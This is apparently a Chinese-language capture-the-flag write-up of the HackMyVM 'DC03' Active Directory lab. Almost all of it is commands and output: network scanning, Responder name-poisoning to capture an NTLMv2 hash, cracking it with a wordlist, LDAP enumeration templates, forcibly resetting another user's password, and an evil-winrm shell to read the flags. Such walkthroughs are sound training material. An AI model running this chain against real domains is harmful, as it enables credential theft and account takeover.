---
date: 2024-11-28T22:42:33+08:00
title : 'HackMyVM-DC03'
categories:
  - Target Machine
tags:
  - hackmyvm
---

```text
$ nmap -sVC -O -sT -p 53,88,135,139,389,445,464,593,636,3268,3269,5985,9389,49664,49667,49672,49696 192.168.31.130 -o nmapscan/nmap_tcp
PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2024-11-29 06:50:43Z)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: SOUPEDECODE.LOCAL0., Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: SOUPEDECODE.LOCAL0., Site: Default-First-Site-Name)
3269/tcp  open  tcpwrapped
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
9389/tcp  open  mc-nmf        .NET Message Framing
49664/tcp open  msrpc         Microsoft Windows RPC
49667/tcp open  msrpc         Microsoft Windows RPC
49672/tcp open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
49696/tcp open  msrpc         Microsoft Windows RPC
MAC Address: 08:00:27:F1:AB:FA (Oracle VirtualBox virtual NIC)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running (JUST GUESSING): Microsoft Windows 2022|11|2016 (97%)
OS CPE: cpe:/o:microsoft:windows_server_2016
Aggressive OS guesses: Microsoft Windows Server 2022 (97%), Microsoft Windows 11 21H2 (91%), Microsoft Windows Server 2016 (91%)
No exact OS matches for host (test conditions non-ideal).
Network Distance: 1 hop
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode:
|   3:1:1:
|_    Message signing enabled and required
|_nbstat: NetBIOS name: DC01, NetBIOS user: <unknown>, NetBIOS MAC: 08:00:27:f1:ab:fa (Oracle VirtualBox virtual NIC)
|_clock-skew: 15h59m57s
| smb2-time:
|   date: 2024-11-29T06:51:35
|_  start_date: N/A

$ crackmapexec smb 192.168.31.130 -u '' -p '' --shares
SMB         192.168.31.130  445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:SOUPEDECODE.LOCAL) (signing:True) (SMBv1:False)
SMB         192.168.31.130  445    DC01             [-] SOUPEDECODE.LOCAL\: STATUS_ACCESS_DENIED
SMB         192.168.31.130  445    DC01             [-] Error enumerating shares: Error occurs while reading from remote(104)

$ sudo responder -I eth0 -v
[*] [NBT-NS] Poisoned answer sent to 192.168.31.130 for name FILESERVER (service: File Server)
[*] [MDNS] Poisoned answer sent to fe80::8497:e2b8:ac25:685f for name FileServer.local
[*] [MDNS] Poisoned answer sent to 192.168.31.130  for name FileServer.local
[*] [LLMNR]  Poisoned answer sent to fe80::8497:e2b8:ac25:685f for name FileServer
[*] [LLMNR]  Poisoned answer sent to 192.168.31.130 for name FileServer
[*] [LLMNR]  Poisoned answer sent to fe80::8497:e2b8:ac25:685f for name FileServer
[*] [MDNS] Poisoned answer sent to 192.168.31.130  for name FileServer.local
[*] [MDNS] Poisoned answer sent to fe80::8497:e2b8:ac25:685f for name FileServer.local
[*] [LLMNR]  Poisoned answer sent to 192.168.31.130 for name FileServer
[SMB] NTLMv2-SSP Client   : fe80::8497:e2b8:ac25:685f
[SMB] NTLMv2-SSP Username : soupedecode\xkate578
[SMB] NTLMv2-SSP Hash     : xkate578::soupedecode:5719e74e94f70df4:C848826B6F004B830841B96B7F1C5D41:0101000000000000801B3DE27B41DB015D097C61074EDCB600000000020008005400410039004E0001001E00570049004E002D0033005900570054003400390046004100480039004A0004003400570049004E002D0033005900570054003400390046004100480039004A002E005400410039004E002E004C004F00430041004C00030014005400410039004E002E004C004F00430041004C00050014005400410039004E002E004C004F00430041004C0007000800801B3DE27B41DB01060004000200000008003000300000000000000000000000004000001AFF4CB4166BC1E4AE822D20C4222CFC3FF5FB1DDAD129FAC1ADC699A7307F680A0010000000000000000000000000000000000009001E0063006900660073002F00460069006C0065005300650072007600650072000000000000000000

$ john --wordlist=/usr/share/wordlists/rockyou.txt hash
jesuschrist      (xkate578)

$ crackmapexec smb 192.168.31.130 -u 'xkate578' -p 'jesuschrist' --shares
SMB         192.168.31.130  445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:SOUPEDECODE.LOCAL) (signing:True) (SMBv1:False)
SMB         192.168.31.130  445    DC01             [+] SOUPEDECODE.LOCAL\xkate578:jesuschrist
SMB         192.168.31.130  445    DC01             [+] Enumerated shares
SMB         192.168.31.130  445    DC01             Share           Permissions     Remark
SMB         192.168.31.130  445    DC01             -----           -----------     ------
SMB         192.168.31.130  445    DC01             ADMIN$                          Remote Admin
SMB         192.168.31.130  445    DC01             C$                              Default share
SMB         192.168.31.130  445    DC01             IPC$            READ            Remote IPC
SMB         192.168.31.130  445    DC01             NETLOGON        READ            Logon server share
SMB         192.168.31.130  445    DC01             share           READ,WRITE
SMB         192.168.31.130  445    DC01             SYSVOL          READ            Logon server share

$ smbclient -U 'xkate578' --password 'jesuschrist' //192.168.31.130/share
Try "help" to get a list of possible commands.
smb: \> dir
  .                                  DR        0  Fri Nov 29 01:59:40 2024
  ..                                  D        0  Thu Aug  1 01:38:08 2024
  desktop.ini                       AHS      282  Thu Aug  1 01:38:08 2024
  user.txt                            A       70  Thu Aug  1 01:39:25 2024

                12942591 blocks of size 4096. 10817194 blocks available
smb: \> get user.txt
getting file \user.txt of size 70 as user.txt (5.7 KiloBytes/sec) (average 5.7 KiloBytes/sec)
12f54a96f64443246930da001cafda8b
```

提取用户：

```text
ldapsearch -x -H ldap://<IP> -D '<DOMAIN>\<username>' -w '<password>' -b "CN=Users,DC=<1_SUBDOMAIN>,DC=<TLD>"
#Example: ldapsearch -x -H ldap://<IP> -D 'MYDOM\john' -w 'johnpassw' -b "CN=Users,DC=mydom,DC=local"
```

提取计算机：

```text
ldapsearch -x -H ldap://<IP> -D '<DOMAIN>\<username>' -w '<password>' -b "CN=Computers,DC=<1_SUBDOMAIN>,DC=<TLD>"
```

提取我的信息：

```text
ldapsearch -x -H ldap://<IP> -D '<DOMAIN>\<username>' -w '<password>' -b "CN=<MY NAME>,CN=Users,DC=<1_SUBDOMAIN>,DC=<TLD>"
```

提取域管理员：

```text
ldapsearch -x -H ldap://<IP> -D '<DOMAIN>\<username>' -w '<password>' -b "CN=Domain Admins,CN=Users,DC=<1_SUBDOMAIN>,DC=<TLD>"
```

提取域用户：

```text
ldapsearch -x -H ldap://<IP> -D '<DOMAIN>\<username>' -w '<password>' -b "CN=Domain Users,CN=Users,DC=<1_SUBDOMAIN>,DC=<TLD>"
```

提取企业管理员：

```text
ldapsearch -x -H ldap://<IP> -D '<DOMAIN>\<username>' -w '<password>' -b "CN=Enterprise Admins,CN=Users,DC=<1_SUBDOMAIN>,DC=<TLD>"
```

数据提取管理员：

```text
ldapsearch -x -H ldap://<IP> -D '<DOMAIN>\<username>' -w '<password>' -b "CN=Administrators,CN=Builtin,DC=<1_SUBDOMAIN>,DC=<TLD>"
```

提取远程桌面组：

```text
ldapsearch -x -H ldap://<IP> -D '<DOMAIN>\<username>' -w '<password>' -b "CN=Remote Desktop Users,CN=Builtin,DC=<1_SUBDOMAIN>,DC=<TLD>"
```

要查看您是否有权访问任何密码，您可以在执行其中一个查询后使用 grep：

```text
<ldapsearchcmd...> | grep -i -A2 -B2 "userpas"
```

保存一下ldap凭证

```text
$ mkdir ldapdomaindump; ldapdomaindump 192.168.31.130 -u 'SOUPEDECODE.LOCAL\xkate578' -p 'jesuschrist' -o ldapdomaindump

$ firefox ldapdomaindump/domain_users_by_group.html

$ impacket-changepasswd 'SOUPEDECODE.LOCAL/fbeth103@192.168.31.130' -altuser 'xkate578' -altpass 'jesuschrist' -newpass 'H4ck3d!' -no-pass -reset
$ rpcclient --dest-ip=192.168.31.130 -U SOUPEDECODE.LOCAL/xkate578%jesuschrist fbeth103
rpcclient $> setuserinfo2 fbeth103 23 h4ck3d!
```

这个地方要注意，机子到了一定时间会禁止你修改fbeth103的密码，所以如果你失败了请尝试再次导入靶机

```text
$ impacket-changepasswd 'SOUPEDECODE.LOCAL/fbeth103@192.168.31.189' -altuser 'xkate578' -altpass 'jesuschrist' -newpass 'H4ck3d!' -no-pass -reset
Impacket v0.12.0 - Copyright Fortra, LLC and its affiliated companies

[*] Setting the password of SOUPEDECODE.LOCAL\fbeth103 as SOUPEDECODE.LOCAL\xkate578
[*] Connecting to DCE/RPC as SOUPEDECODE.LOCAL\xkate578
[*] Password was changed successfully.
[!] User no longer has valid AES keys for Kerberos, until they change their password again.

$ evil-winrm -i 192.168.31.189 -u 'fbeth103' -p 'H4ck3d!'
*Evil-WinRM* PS C:\Users\fbeth103\Documents> whoami
soupedecode\fbeth103

*Evil-WinRM* PS C:\Users\Administrator\Desktop> type root.txt
b8e59a7d4020792c412da75e589ff4fc
```
